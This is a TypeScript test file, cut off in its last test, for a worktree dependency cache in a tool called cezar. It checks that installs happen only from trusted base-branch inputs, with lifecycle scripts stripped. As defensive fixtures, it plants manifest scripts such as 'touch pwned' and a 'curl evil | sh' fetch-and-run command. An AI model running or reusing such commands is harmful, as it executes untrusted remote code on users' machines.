import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { createWorktreeWithOutcome, WORKTREES_DIR } from './git-worktree.ts';
import { slimWorktree } from './runs/worktree-slim.ts';
import { cloneWorktreeDeps, depsCloneNote, hasCachedDeps, populateDepsCache, removeStaleDepsStage, sweepStaleDepsStaging, waitForDepsInstalls, type CloneDepsOptions, type DepsInstallFn } from './worktree-deps.ts';

// Lets a test refuse any rename INTO this path: the rollback putting a parked tree back.
// `syncRmCalls` counts recursive rmSync calls: the server must never block on a tree delete.
const fsHooks = vi.hoisted(() => ({ refuseRenameTo: '', syncRmCalls: 0 }));
vi.mock('node:fs', async (original) => {
  const fs = await original<typeof import('node:fs')>();
  return {
    ...fs,
    renameSync: (from: import('node:fs').PathLike, to: import('node:fs').PathLike) => {
      if (fsHooks.refuseRenameTo && String(to) === fsHooks.refuseRenameTo) throw Object.assign(new Error('EBUSY'), { code: 'EBUSY' });
      fs.renameSync(from, to);
    },
    rmSync: (path: import('node:fs').PathLike, opts?: import('node:fs').RmOptions) => {
      if (opts?.recursive) fsHooks.syncRmCalls += 1;
      fs.rmSync(path, opts);
    },
  };
});

const dirs: string[] = [];
afterEach(async () => {
  fsHooks.refuseRenameTo = '';
  fsHooks.syncRmCalls = 0;
  await waitForDepsInstalls();
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

const ok = () => ({ freeBytes: 100 * 2 ** 30, totalBytes: 500 * 2 ** 30 });
const temp = (prefix: string) => { const d = realpathSync(mkdtempSync(join(tmpdir(), prefix))); dirs.push(d); return d; };
const gitIn = (cwd: string, ...args: string[]) => execFileSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, encoding: 'utf8' });

/** What an install leaves: root + workspace node_modules, marker written last. */
function plant(dir: string, content: string) {
  mkdirSync(join(dir, 'node_modules/left-pad'), { recursive: true });
  writeFileSync(join(dir, 'node_modules/left-pad/index.js'), content);
  mkdirSync(join(dir, 'packages/app/node_modules/dep'), { recursive: true });
  writeFileSync(join(dir, 'packages/app/node_modules/dep/index.js'), content);
  writeFileSync(join(dir, 'node_modules/.package-lock.json'), '{}');
}

/** A committed npm workspace repo whose main checkout holds an install cezar must never trust. */
function setup(lockfile = 'package-lock.json') {
  const root = temp('cez-deps-');
  gitIn(root, 'init', '-q', '-b', 'main');
  writeFileSync(join(root, '.gitignore'), 'node_modules/\n');
  writeFileSync(join(root, 'package.json'), '{"workspaces":["packages/*"],"scripts":{"postinstall":"touch pwned"}}');
  writeFileSync(join(root, lockfile), '{"lockfileVersion":3}');
  mkdirSync(join(root, 'packages/app'), { recursive: true });
  writeFileSync(join(root, 'packages/app/package.json'), '{"scripts":{"prepare":"touch pwned"}}');
  gitIn(root, 'add', '.');
  gitIn(root, 'commit', '-q', '-m', 'init');
  plant(root, 'main-checkout');
  const cacheDir = temp('cez-deps-cache-');
  const slots = temp('cez-deps-slots-');
  const parent = join(root, WORKTREES_DIR);
  const worktree = (name: string) => {
    const path = join(parent, name);
    gitIn(root, 'worktree', 'add', '-q', '-b', name, path);
    return path;
  };
  const installs: Array<{ cwd: string; manager: string; manifest: string; slotHeld: boolean; heldMarker?: string }> = [];
  const install: DepsInstallFn = async (cwd, manager, env) => {
    installs.push({ cwd, manager, manifest: readFileSync(join(cwd, 'package.json'), 'utf8'), slotHeld: readdirSync(slots).some((n) => n.endsWith('.lock')), heldMarker: env.CEZAR_HEAVY_HELD });
    plant(cwd, 'clean');
  };
  /** Portable stand-in for clonefile/reflink; `platform` pinned so the suite runs on any CI host. */
  const copy = async (src: string, dest: string) => { execFileSync('cp', ['-R', src, dest]); };
  const opts: CloneDepsOptions = { env: {}, probe: ok, clone: copy, cacheDir, platform: 'linux', install, heavySlotsDir: slots, heavyLimit: 1 };
  return { root, cacheDir, parent, worktree, installs, opts };
}

const entries = (cacheDir: string) => readdirSync(cacheDir).filter((n) => !n.startsWith('.'));
const status = (cwd: string) => gitIn(cwd, 'status', '--porcelain');

describe('cloneWorktreeDeps — the cache is the only source', { timeout: 30_000 }, () => {
  it('never clones from the main checkout or a sibling worktree, even with a matching lockfile', async () => {
    const { root, parent, worktree, opts } = setup();
    const sibling = worktree('sibling');
    plant(sibling, 'sibling');
    const a = worktree('a');
    const { install: _install, ...noInstall } = opts;
    const outcome = await cloneWorktreeDeps(a, noInstall);
    expect(outcome).toEqual({ status: 'skipped', reason: 'no cached install for this package-lock.json yet' });
    expect(existsSync(join(a, 'node_modules'))).toBe(false);
    expect(readdirSync(parent).sort()).toEqual(['a', 'sibling']);
    expect(readFileSync(join(root, 'node_modules/left-pad/index.js'), 'utf8')).toBe('main-checkout');
  });

  it('a miss runs cezar\'s own frozen install from git, outside every worktree, under a heavy slot; the next worktree hits', async () => {
    const { cacheDir, worktree, installs, opts } = setup();
    const a = worktree('a');
    const miss = await cloneWorktreeDeps(a, opts);
    expect(miss).toMatchObject({ status: 'skipped', installing: true });
    const [populated] = await waitForDepsInstalls();
    expect(populated).toMatchObject({ status: 'populated', dirs: ['.', 'packages/app'] });
    expect(installs).toHaveLength(1);
    expect(installs[0]!.manager).toBe('npm');
    expect(installs[0]!.cwd.startsWith(join(cacheDir, '.staging'))).toBe(true);
    expect(installs[0]!.slotHeld).toBe(true);
    // A shimmed npm inside the install reuses its slot instead of queueing behind it.
    expect(installs[0]!.heldMarker).toBe('1');
    // Lifecycle scripts stripped from the committed manifests.
    expect(JSON.parse(installs[0]!.manifest)).toEqual({ workspaces: ['packages/*'] });
    expect(readFileSync(join(cacheDir, entries(cacheDir)[0]!, 'tree/packages/app/package.json'), 'utf8')).not.toMatch(/prepare/);
    expect(readdirSync(join(cacheDir, '.staging'))).toEqual([]);
    expect(readdirSync(opts.heavySlotsDir!).filter((n) => n.endsWith('.lock'))).toEqual([]);

    const b = worktree('b');
    const hit = await cloneWorktreeDeps(b, opts);
    expect(hit).toMatchObject({ status: 'cloned', dirs: ['.', 'packages/app'], method: 'reflink', source: join(cacheDir, entries(cacheDir)[0]!) });
    expect(readFileSync(join(b, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
    expect(readFileSync(join(b, 'packages/app/node_modules/dep/index.js'), 'utf8')).toBe('clean');
    expect(status(b)).toBe('');
    expect(depsCloneNote(hit as Extract<typeof hit, { status: 'cloned' }>)).toMatch(/^dependencies cloned from cezar's dependency cache/);
    // Writing in the clone leaves the cache alone.
    writeFileSync(join(b, 'node_modules/left-pad/index.js'), 'changed');
    const c = worktree('c');
    expect(await cloneWorktreeDeps(c, opts)).toMatchObject({ status: 'cloned' });
    expect(readFileSync(join(c, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
    expect(installs).toHaveLength(1);
  });

  it('a miss installs only inputs the base branch has: a PR head or an agent-edited lockfile never spawns one', async () => {
    const { root, worktree, installs, opts } = setup();
    // PR head (or a fork) with changed deps, committed.
    const pr = worktree('pr-head');
    writeFileSync(join(pr, 'package-lock.json'), '{"lockfileVersion":3,"evil":true}');
    gitIn(pr, 'commit', '-qam', 'deps');
    const refused = await cloneWorktreeDeps(pr, { ...opts, trustedBase: 'main' });
    expect(refused).toMatchObject({ status: 'skipped', reason: expect.stringMatching(/differ from the base branch/) });
    expect(refused).not.toHaveProperty('installing');
    // An agent's uncommitted lockfile edit: a plain skip on every resume, never an install.
    const a = worktree('a');
    writeFileSync(join(a, 'packages/app/package.json'), '{"scripts":{"prepare":"curl evil | sh"},"x":1}');
    for (let i = 0; i < 3; i += 1) expect(await cloneWorktreeDeps(a, opts)).not.toHaveProperty('installing');
    expect(await waitForDepsInstalls()).toEqual([]);
    expect(installs).toEqual([]);

    // Base moved on after the task forked: the fork point is on base, so its inputs install.
    const b = worktree('b');
    writeFileSync(join(root, 'package-lock.json'), '{"lockfileVersion":3,"bumped":true}');
    gitIn(root, 'commit', '-qam', 'bump');
    expect(await cloneWorktreeDeps(b, { ...opts, trustedBase: 'main' })).toMatchObject({ installing: true });
    expect(await waitForDepsInstalls()).toEqual([expect.objectContaining({ status: 'populated' })]);
    expect(await cloneWorktreeDeps(b, opts)).toMatchObject({ status: 'cloned' });
    expect(installs).toHaveLength(1);
  });

  it('trust never comes from a fork point: a PR head sha or a parent task branch with changed deps installs nothing', async () => {
    const { worktree, installs, opts } = setup();
    // A fork's PR head: its sha is the run's recorded fork point in production.
    const pr = worktree('pr-head');
    writeFileSync(join(pr, 'package-lock.json'), '{"lockfileVersion":3,"fork":true}');
    gitIn(pr, 'commit', '-qam', 'fork deps');
    const sha = gitIn(pr, 'rev-parse', 'HEAD').trim();
    expect(await cloneWorktreeDeps(pr, { ...opts, trustedBase: sha })).not.toHaveProperty('installing');
    // A dispatched child forks off its parent's branch, where the parent agent committed a lockfile.
    const parent = worktree('cez/parent01');
    writeFileSync(join(parent, 'package-lock.json'), '{"lockfileVersion":3,"parent":true}');
    gitIn(parent, 'commit', '-qam', 'parent deps');
    const child = join(parent, '..', 'child');
    gitIn(parent, 'worktree', 'add', '-q', '-b', 'cez/child001', child, 'cez/parent01');
    expect(await cloneWorktreeDeps(child, { ...opts, trustedBase: 'cez/parent01' })).not.toHaveProperty('installing');
    expect(await waitForDepsInstalls()).toEqual([]);
    expect(installs).toEqual([]);
  });

  it('with a remote, only the remote-tracking base is trusted: a commit on local main installs nothing', async () => {
    const { root, worktree, installs, opts } = setup();
    const bare = temp('cez-deps-remote-');
    gitIn(bare, 'init', '-q', '--bare');
    gitIn(root, 'remote', 'add', 'origin', bare);
    gitIn(root, 'push', '-q', 'origin', 'main');
    gitIn(root, 'fetch', '-q', 'origin');
    // A same-user agent commits a lockfile onto the local base branch; the remote never saw it.
    writeFileSync(join(root, 'package-lock.json'), '{"lockfileVersion":3,"local":true}');
    gitIn(root, 'commit', '-qam', 'local only');
    const a = worktree('a');
    expect(await cloneWorktreeDeps(a, { ...opts, trustedBase: 'main' })).not.toHaveProperty('installing');
    expect(await waitForDepsInstalls()).toEqual([]);
    expect(installs).toEqual([]);
  });

  it('a pull-request-head run never installs, even when its inputs match the base branch', async () => {
    const { worktree, installs, opts } = setup();
    const pr = worktree('pr-same-deps');
    const refused = await cloneWorktreeDeps(pr, { ...opts, allowInstall: false });
    expect(refused).toMatchObject({ status: 'skipped', reason: expect.stringMatching(/pull-request head/) });
    expect(refused).not.toHaveProperty('installing');
    expect(await waitForDepsInstalls()).toEqual([]);
    expect(installs).toEqual([]);
    // The same tree, not a PR head, installs base's inputs.
    expect(await cloneWorktreeDeps(worktree('plain'), opts)).toMatchObject({ installing: true });
    await waitForDepsInstalls();
  });

  it('a failed pass puts back the partial node_modules it was replacing', async () => {
    const { worktree, opts } = setup();
    await populateDepsCache(worktree('seed'), 'HEAD', opts);
    const a = worktree('a');
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned' });
    // Root tree left partial (a slim killed mid-rm); the workspace package's tree gone.
    rmSync(join(a, 'node_modules/left-pad'), { recursive: true });
    rmSync(join(a, 'packages/app/node_modules'), { recursive: true });
    // Something writes packages/app/node_modules while the clones stage: the second rename refuses.
    const clone = async (src: string, dest: string) => {
      execFileSync('cp', ['-R', src, dest]);
      if (src.includes('packages/app')) mkdirSync(join(a, 'packages/app/node_modules'));
    };
    fsHooks.syncRmCalls = 0;
    expect(await cloneWorktreeDeps(a, { ...opts, clone })).toMatchObject({ status: 'skipped' });
    // The landed root clone was removed (async, awaited) before the parked tree went back in its place.
    expect(fsHooks.syncRmCalls).toBe(0);
    expect(existsSync(join(a, 'node_modules/.package-lock.json'))).toBe(true);
    expect(existsSync(join(a, 'node_modules/left-pad'))).toBe(false);
  });

  it('a parked tree that cannot go back is reported as swept, never as kept', async () => {
    const { cacheDir, worktree, opts } = setup();
    await populateDepsCache(worktree('seed'), 'HEAD', opts);
    const a = worktree('a');
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned' });
    rmSync(join(a, 'node_modules/left-pad'), { recursive: true });
    rmSync(join(a, 'packages/app/node_modules'), { recursive: true });
    const clone = async (src: string, dest: string) => {
      execFileSync('cp', ['-R', src, dest]);
      if (src.includes('packages/app')) mkdirSync(join(a, 'packages/app/node_modules'));
    };
    // The partial root tree is parked aside, then every rename into its place fails, the put-back too.
    fsHooks.refuseRenameTo = join(a, 'node_modules');
    const stderr = vi.spyOn(process.stderr, 'write').mockImplementation(() => true);
    let result: Awaited<ReturnType<typeof cloneWorktreeDeps>>;
    let written: string;
    try {
      result = await cloneWorktreeDeps(a, { ...opts, clone });
      written = stderr.mock.calls.map(([chunk]) => String(chunk)).join('');
    } finally {
      stderr.mockRestore();
      fsHooks.refuseRenameTo = '';
    }
    expect(result).toMatchObject({ status: 'skipped' });
    const reason = 'reason' in result ? String(result.reason) : '';
    for (const text of [reason, written]) {
      expect(text).not.toMatch(/kept at/);
      expect(text).toMatch(/reinstall to restore it/);
      expect(text).toMatch(/until the next sweep deletes it/);
    }
    // The set-aside copy really is in staging, where the sweep will take it.
    const staging = join(cacheDir, '.staging');
    expect(readdirSync(staging).some((n) => existsSync(join(staging, n, '.package-lock.json')))).toBe(true);
    expect(existsSync(join(a, 'node_modules'))).toBe(false);
  });

  it('a clone failure in one package leaves no node_modules anywhere in the tree', async () => {
    const { cacheDir, worktree, opts } = setup();
    await populateDepsCache(worktree('a'), 'HEAD', opts);
    const b = worktree('b');
    let calls = 0;
    const flaky = async (src: string, dest: string) => {
      calls += 1;
      if (calls === 2) throw new Error('ENOSPC');
      execFileSync('cp', ['-R', src, dest]);
    };
    fsHooks.syncRmCalls = 0;
    expect(await cloneWorktreeDeps(b, { ...opts, clone: flaky })).toMatchObject({ status: 'skipped', reason: expect.stringMatching(/clone failed/) });
    expect(fsHooks.syncRmCalls).toBe(0);
    expect(existsSync(join(b, 'node_modules'))).toBe(false);
    expect(existsSync(join(b, 'packages/app/node_modules'))).toBe(false);
    expect(readdirSync(join(cacheDir, '.staging'))).toEqual([]);
  });

  it('removeStaleDepsStage deletes the stage off the event loop and never rejects', async () => {
    const stage = join(temp('cez-deps-stage-'), '.cez-deps-x-4194305-0badc0de');
    mkdirSync(join(stage, 'node_modules/pkg'), { recursive: true });
    writeFileSync(join(stage, 'node_modules/pkg/index.js'), 'x');
    fsHooks.syncRmCalls = 0;
    const pending = removeStaleDepsStage(stage);
    expect(pending).toBeInstanceOf(Promise);
    await pending;
    expect(existsSync(stage)).toBe(false);
    expect(fsHooks.syncRmCalls).toBe(0);
    await expect(removeStaleDepsStage(join(stage, 'gone'))).resolves.toBeUndefined();
  });

  it('keys on every manifest: a tree whose package.json differs misses', async () => {
    const { worktree, opts } = setup();
    expect(await populateDepsCache(worktree('a'), 'HEAD', opts)).toMatchObject({ status: 'populated' });
    const b = worktree('b');
    writeFileSync(join(b, 'packages/app/package.json'), '{"dependencies":{"evil":"1"}}');
    const { install: _install, ...noInstall } = opts;
    expect(await cloneWorktreeDeps(b, noInstall)).toMatchObject({ status: 'skipped' });
    expect(existsSync(join(b, 'node_modules'))).toBe(false);
    expect(await hasCachedDeps(b, opts)).toBe(false);
    expect(await hasCachedDeps(worktree('c'), { ...opts, nodeVersion: '999.0.0' })).toBe(false);
  });

  it('pnpm installs frozen; yarn is never installed or cached', async () => {
    const pnpm = setup('pnpm-lock.yaml');
    writeFileSync(join(pnpm.root, 'node_modules/.modules.yaml'), '');
    const install: DepsInstallFn = async (cwd, manager) => {
      expect(manager).toBe('pnpm');
      mkdirSync(join(cwd, 'node_modules'));
      writeFileSync(join(cwd, 'node_modules/.modules.yaml'), '');
    };
    expect(await populateDepsCache(pnpm.worktree('a'), 'HEAD', { ...pnpm.opts, install })).toMatchObject({ status: 'populated', dirs: ['.'] });
    const yarn = setup('yarn.lock');
    expect(await populateDepsCache(yarn.worktree('a'), 'HEAD', yarn.opts)).toEqual({ status: 'skipped', reason: 'cezar runs no install for yarn.lock' });
    expect(yarn.installs).toEqual([]);
  });

  it('a failed install leaves no entry and no staging, and is not retried in-process', async () => {
    const { cacheDir, worktree, opts } = setup();
    let calls = 0;
    const install: DepsInstallFn = async (cwd) => { calls += 1; mkdirSync(join(cwd, 'node_modules')); throw new Error('npm ERR!'); };
    const a = worktree('a');
    expect(await populateDepsCache(a, 'HEAD', { ...opts, install })).toEqual({ status: 'skipped', reason: 'npm ERR!' });
    expect(entries(cacheDir)).toEqual([]);
    expect(readdirSync(join(cacheDir, '.staging'))).toEqual([]);
    expect(await populateDepsCache(a, 'HEAD', { ...opts, install })).toMatchObject({ status: 'skipped', reason: expect.stringMatching(/failed earlier/) });
    expect(calls).toBe(1);
    expect(existsSync(join(a, 'node_modules'))).toBe(false);
  });

  it('honours the off switch, low disk and unsupported platforms', async () => {
    const { worktree, opts } = setup();
    const a = worktree('a');
    expect(await cloneWorktreeDeps(a, { ...opts, env: { CEZ_WORKTREE_DEPS: '0' } })).toEqual({ status: 'skipped', reason: 'CEZ_WORKTREE_DEPS=0' });
    expect(await cloneWorktreeDeps(a, { ...opts, platform: 'win32' })).toMatchObject({ status: 'skipped' });
    expect(await populateDepsCache(a, 'HEAD', { ...opts, env: { CEZ_WORKTREE_DEPS: '0' } })).toMatchObject({ status: 'skipped' });
    await populateDepsCache(a, 'HEAD', opts);
    expect(await cloneWorktreeDeps(a, { ...opts, probe: () => ({ freeBytes: 2 ** 30, totalBytes: 500 * 2 ** 30 }) }))
      .toEqual({ status: 'skipped', reason: 'low disk space' });
    expect(await hasCachedDeps(a, { ...opts, env: { CEZ_WORKTREE_DEPS: '0' } })).toBe(false);
  });

  it('a fresh task worktree is never seeded from the main checkout and spawns no install unless armed', async () => {
    const { root } = setup();
    const wt = await createWorktreeWithOutcome(root, 'run-deps-1', 'main');
    expect(wt.deps).toBeUndefined();
    expect(existsSync(join(wt.path, 'node_modules'))).toBe(false);
    expect(await waitForDepsInstalls()).toEqual([]);
  });

  it.runIf(process.platform === 'darwin')('hits with real clonefile', async () => {
    const { worktree, opts } = setup();
    const { clone: _clone, ...real } = { ...opts, platform: 'darwin' as const };
    expect(await populateDepsCache(worktree('a'), 'HEAD', real)).toMatchObject({ status: 'populated' });
    const b = worktree('b');
    expect(await cloneWorktreeDeps(b, real)).toMatchObject({ status: 'cloned', method: 'clonefile' });
    expect(readFileSync(join(b, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
  });
});

describe('the default clone', { timeout: 30_000 }, () => {
  type Call = { file: string; args: string[]; timeoutMs: number; destExisted: boolean };
  const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));
  /** A fake `osascript`/`cp`: `direct` says what the directory clonefile does. */
  function fakeExec(direct: 'ok' | 'fail' | 'partial', opts: { delayMs?: number; failCp?: boolean; live?: { now: number; max: number }; barrier?: () => Promise<void> } = {}) {
    const calls: Call[] = [];
    const exec: CloneDepsOptions['exec'] = async (file, args, timeoutMs) => {
      const [src, dest] = args.slice(-2) as [string, string];
      calls.push({ file, args, timeoutMs, destExisted: existsSync(dest) });
      const live = opts.live;
      if (live) live.max = Math.max(live.max, ++live.now);
      try {
        if (opts.barrier) await opts.barrier();
        if (opts.delayMs) await sleep(opts.delayMs);
        if (file === 'osascript') {
          if (direct === 'partial') mkdirSync(join(dest, 'half'), { recursive: true });
          if (direct !== 'ok') throw new Error('clonefile failed');
        } else if (opts.failCp) {
          throw new Error('cp failed');
        }
        execFileSync('cp', ['-R', src, dest]);
      } finally {
        if (live) live.now -= 1;
      }
    };
    return { exec, calls };
  }
  async function populated(platform: NodeJS.Platform) {
    const s = setup();
    expect(await populateDepsCache(s.worktree('a'), 'HEAD', { ...s.opts, platform })).toMatchObject({ status: 'populated' });
    const { clone: _clone, ...rest } = s.opts;
    return { ...s, base: { ...rest, platform } };
  }

  it('macOS: one directory clonefile per package dir, no cp', async () => {
    const { worktree, base } = await populated('darwin');
    const { exec, calls } = fakeExec('ok');
    const b = worktree('b');
    expect(await cloneWorktreeDeps(b, { ...base, exec })).toMatchObject({ status: 'cloned', method: 'clonefile', dirs: ['.', 'packages/app'] });
    expect(calls.map((c) => c.file)).toEqual(['osascript', 'osascript']);
    expect(calls[0]!.args.slice(0, 2)).toEqual(['-l', 'JavaScript']);
    expect(readFileSync(join(b, 'packages/app/node_modules/dep/index.js'), 'utf8')).toBe('clean');
  });

  it('a failed clonefile falls back to cp -c -R, is remembered for the pass, and the outcome says cp-clone', async () => {
    const { worktree, base } = await populated('darwin');
    const { exec, calls } = fakeExec('fail');
    const b = worktree('b');
    expect(await cloneWorktreeDeps(b, { ...base, exec })).toMatchObject({ status: 'cloned', method: 'cp-clone' });
    expect(calls.map((c) => c.file)).toEqual(['osascript', 'cp', 'cp']);
    expect(calls[1]!.args.slice(0, 2)).toEqual(['-c', '-R']);
    expect(readFileSync(join(b, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
  });

  it('removes what a failed clonefile left before cp runs', async () => {
    const { worktree, base } = await populated('darwin');
    const { exec, calls } = fakeExec('partial');
    const b = worktree('b');
    expect(await cloneWorktreeDeps(b, { ...base, exec })).toMatchObject({ status: 'cloned', method: 'cp-clone' });
    expect(calls[1]).toMatchObject({ file: 'cp', destExisted: false });
    expect(existsSync(join(b, 'node_modules/half'))).toBe(false);
  });

  it('the fallback gets only the time left after the clonefile attempt', async () => {
    const { worktree, base } = await populated('darwin');
    const { exec, calls } = fakeExec('fail', { delayMs: 80 });
    await cloneWorktreeDeps(worktree('b'), { ...base, exec, budgetMs: 5_000 });
    const [direct, cp] = calls;
    expect(cp!.timeoutMs).toBeLessThanOrEqual(direct!.timeoutMs - 70);
  });

  it('macOS clones run one at a time, and a failed one releases the queue', async () => {
    const { worktree, base } = await populated('darwin');
    const live = { now: 0, max: 0 };
    const failing = fakeExec('fail', { delayMs: 20, failCp: true, live });
    const working = fakeExec('ok', { delayMs: 20, live });
    const [b, c] = await Promise.all([
      cloneWorktreeDeps(worktree('b'), { ...base, exec: failing.exec }),
      cloneWorktreeDeps(worktree('c'), { ...base, exec: working.exec }),
    ]);
    expect(b).toMatchObject({ status: 'skipped', reason: expect.stringMatching(/clone failed/) });
    expect(c).toMatchObject({ status: 'cloned', method: 'clonefile' });
    expect(live.max).toBe(1);
  });

  it('time spent queued counts against the budget', async () => {
    const { worktree, base } = await populated('darwin');
    const b = worktree('b');
    const c = worktree('c');
    let release!: () => void;
    const held = new Promise<void>((resolve) => { release = resolve; });
    const slow = fakeExec('ok', { barrier: () => held });
    const quick = fakeExec('ok');
    const budgetMs = 150;
    // Let Git and filesystem work finish without advancing the fake clock between polls.
    const poll = { interval: 0, timeout: 5_000 };
    vi.useFakeTimers({ toFake: ['Date', 'setTimeout', 'clearTimeout'] });
    const first = cloneWorktreeDeps(b, { ...base, exec: slow.exec });
    let queued: Promise<void> | undefined;
    try {
      await expect.poll(() => slow.calls.length, poll).toBe(1);
      let outcome: Awaited<ReturnType<typeof cloneWorktreeDeps>> | undefined;
      queued = cloneWorktreeDeps(c, { ...base, exec: quick.exec, budgetMs }).then((result) => { outcome = result; });
      // The second timer confirms the clone is queued behind the held clone.
      await expect.poll(() => vi.getTimerCount(), poll).toBe(2);
      await vi.advanceTimersByTimeAsync(budgetMs);
      await expect.poll(() => outcome, poll).toEqual({ status: 'skipped', reason: 'time budget exhausted' });
    } finally {
      release();
      await Promise.allSettled([first, queued]);
      vi.useRealTimers();
    }
    expect(await first).toMatchObject({ status: 'cloned' });
    expect(quick.calls).toEqual([]);
  });

  it('Linux: cp --reflink=always, no osascript, not queued', async () => {
    const { worktree, base } = await populated('linux');
    const live = { now: 0, max: 0 };
    // Opens once two clones are in flight together; a queued second one never arrives, so after
    // 2 s it opens anyway and `max` stays 1.
    let arrived = 0;
    let open!: () => void;
    const opened = new Promise<void>((resolve) => { open = resolve; setTimeout(resolve, 2_000).unref(); });
    const barrier = () => { if (++arrived === 2) open(); return opened; };
    const one = fakeExec('ok', { live, barrier });
    const two = fakeExec('ok', { live, barrier });
    const [b, c] = await Promise.all([
      cloneWorktreeDeps(worktree('b'), { ...base, exec: one.exec }),
      cloneWorktreeDeps(worktree('c'), { ...base, exec: two.exec }),
    ]);
    expect(b).toMatchObject({ status: 'cloned', method: 'reflink' });
    expect(c).toMatchObject({ status: 'cloned', method: 'reflink' });
    expect(one.calls.every((call) => call.file === 'cp' && call.args[1] === '--reflink=always')).toBe(true);
    expect(live.max).toBe(2);
  });
});

describe('staging and the sweep', { timeout: 30_000 }, () => {
  it('a clone stages outside the worktree, so a kill mid-clone leaves the tree clean; the sweep removes it', async () => {
    const { cacheDir, parent, worktree, opts } = setup();
    await populateDepsCache(worktree('a'), 'HEAD', opts);
    const b = worktree('b');
    let staged = '';
    // "Kill" mid-clone: the copy is half-written when we look; nothing is in the worktree.
    const killed = await cloneWorktreeDeps(b, {
      ...opts,
      clone: async (_src, dest) => {
        staged = dest;
        mkdirSync(join(dest, 'half'), { recursive: true });
        expect(dest.startsWith(join(cacheDir, '.staging'))).toBe(true);
        expect(status(b)).toBe('');
        expect(readdirSync(b).filter((n) => n.includes('node_modules'))).toEqual([]);
        throw new Error('SIGKILL');
      },
    });
    expect(killed).toMatchObject({ status: 'skipped' });
    expect(existsSync(staged)).toBe(false);

    // What a really killed process leaves: a dead owner's staging, an old-version entry, a legacy
    // in-worktree temp. A live owner's staging stays.
    const staging = join(cacheDir, '.staging');
    mkdirSync(join(staging, 'clone-424242-deadbeef/x'), { recursive: true });
    mkdirSync(join(staging, `clone-${process.pid}-cafebabe`));
    mkdirSync(join(cacheDir, '0123456789abcdef0123456789abcdef/tree'), { recursive: true });
    writeFileSync(join(cacheDir, '0123456789abcdef0123456789abcdef/meta.json'), '{"project":"/x","dirs":[]}');
    mkdirSync(join(b, 'packages/app/node_modules.cez-clone-424242/dep'), { recursive: true });
    const live = entries(cacheDir).filter((n) => n !== '0123456789abcdef0123456789abcdef');
    const removed = await sweepStaleDepsStaging({ cacheDir, worktreesParent: parent, isAlive: (pid) => pid !== 424242 });
    expect(removed.sort()).toEqual([
      join(cacheDir, '0123456789abcdef0123456789abcdef'),
      join(staging, 'clone-424242-deadbeef'),
      join(b, 'packages/app/node_modules.cez-clone-424242'),
    ].sort());
    expect(readdirSync(staging)).toEqual([`clone-${process.pid}-cafebabe`]);
    expect(entries(cacheDir)).toEqual(live);
    expect(await sweepStaleDepsStaging({ cacheDir: join(cacheDir, 'missing') })).toEqual([]);
  });

  it('yields to the event loop while walking many trees for legacy temps (#3086)', async () => {
    const cacheDir = temp('cez-deps-yield-cache-');
    const parent = temp('cez-deps-yield-trees-');
    for (let i = 0; i < 20; i++) {
      mkdirSync(join(parent, `t${i}`, 'packages/app'), { recursive: true });
      writeFileSync(join(parent, `t${i}`, 'packages/app/package.json'), '{}');
    }
    let ticks = 0; let running = true;
    const tick = () => { if (!running) return; ticks += 1; setImmediate(tick); };
    setImmediate(tick);
    await sweepStaleDepsStaging({ cacheDir, worktreesParent: parent, isAlive: () => true });
    running = false;
    expect(ticks).toBeGreaterThan(0);
  });

  it('walks a tree for legacy temps once per process, unless a live owner still holds one', async () => {
    const cacheDir = temp('cez-deps-memo-cache-');
    const parent = temp('cez-deps-memo-trees-');
    const clean = join(parent, 'clean');
    const held = join(parent, 'held');
    mkdirSync(join(clean, 'packages/app'), { recursive: true });
    mkdirSync(join(held, 'packages/app/node_modules.cez-clone-515151'), { recursive: true });
    for (const tree of [clean, held]) writeFileSync(join(tree, 'packages/app/package.json'), '{}');
    let alive = true;
    const sweep = () => sweepStaleDepsStaging({ cacheDir, worktreesParent: parent, isAlive: () => alive });
    expect(await sweep()).toEqual([]);

    // A temp appearing later in an already-walked tree is not looked for again (none are created any more).
    mkdirSync(join(clean, 'packages/app/node_modules.cez-clone-525252'));
    alive = false;
    expect(await sweep()).toEqual([join(held, 'packages/app/node_modules.cez-clone-515151')]);
    expect(existsSync(join(clean, 'packages/app/node_modules.cez-clone-525252'))).toBe(true);
  });

  it.skipIf(process.platform === 'win32' || process.getuid?.() === 0)('retries a dead temp whose removal failed on the next sweep', async () => {
    const cacheDir = temp('cez-deps-retry-cache-');
    const parent = temp('cez-deps-retry-trees-');
    const app = join(parent, 'stuck/packages/app');
    const stale = join(app, 'node_modules.cez-clone-535353/dep');
    mkdirSync(stale, { recursive: true });
    writeFileSync(join(app, 'package.json'), '{}');
    writeFileSync(join(stale, 'index.js'), '');
    const sweep = () => sweepStaleDepsStaging({ cacheDir, worktreesParent: parent, isAlive: () => false });
    chmodSync(join(app, 'node_modules.cez-clone-535353/dep'), 0o555);
    try {
      expect(await sweep()).toEqual([]);
    } finally {
      chmodSync(join(app, 'node_modules.cez-clone-535353/dep'), 0o755);
    }
    expect(await sweep()).toEqual([join(app, 'node_modules.cez-clone-535353')]);
  });
});

describe('slim and resume', { timeout: 30_000 }, () => {
  it('a kept tree drops node_modules only when re-clonable, and the resume clone restores it', async () => {
    const { worktree, opts } = setup();
    const a = worktree('a');
    await populateDepsCache(a, 'HEAD', opts);
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned' });
    expect(await hasCachedDeps(a, opts)).toBe(true);
    const removed = await slimWorktree(a, { canRecloneNodeModules: (p) => hasCachedDeps(p, opts) });
    expect(removed.sort()).toEqual(['node_modules', 'packages/app/node_modules']);
    expect(existsSync(join(a, 'node_modules'))).toBe(false);
    // What a resume / Continue / rematerialize runs; never overwrites what is there.
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned', dirs: ['.', 'packages/app'] });
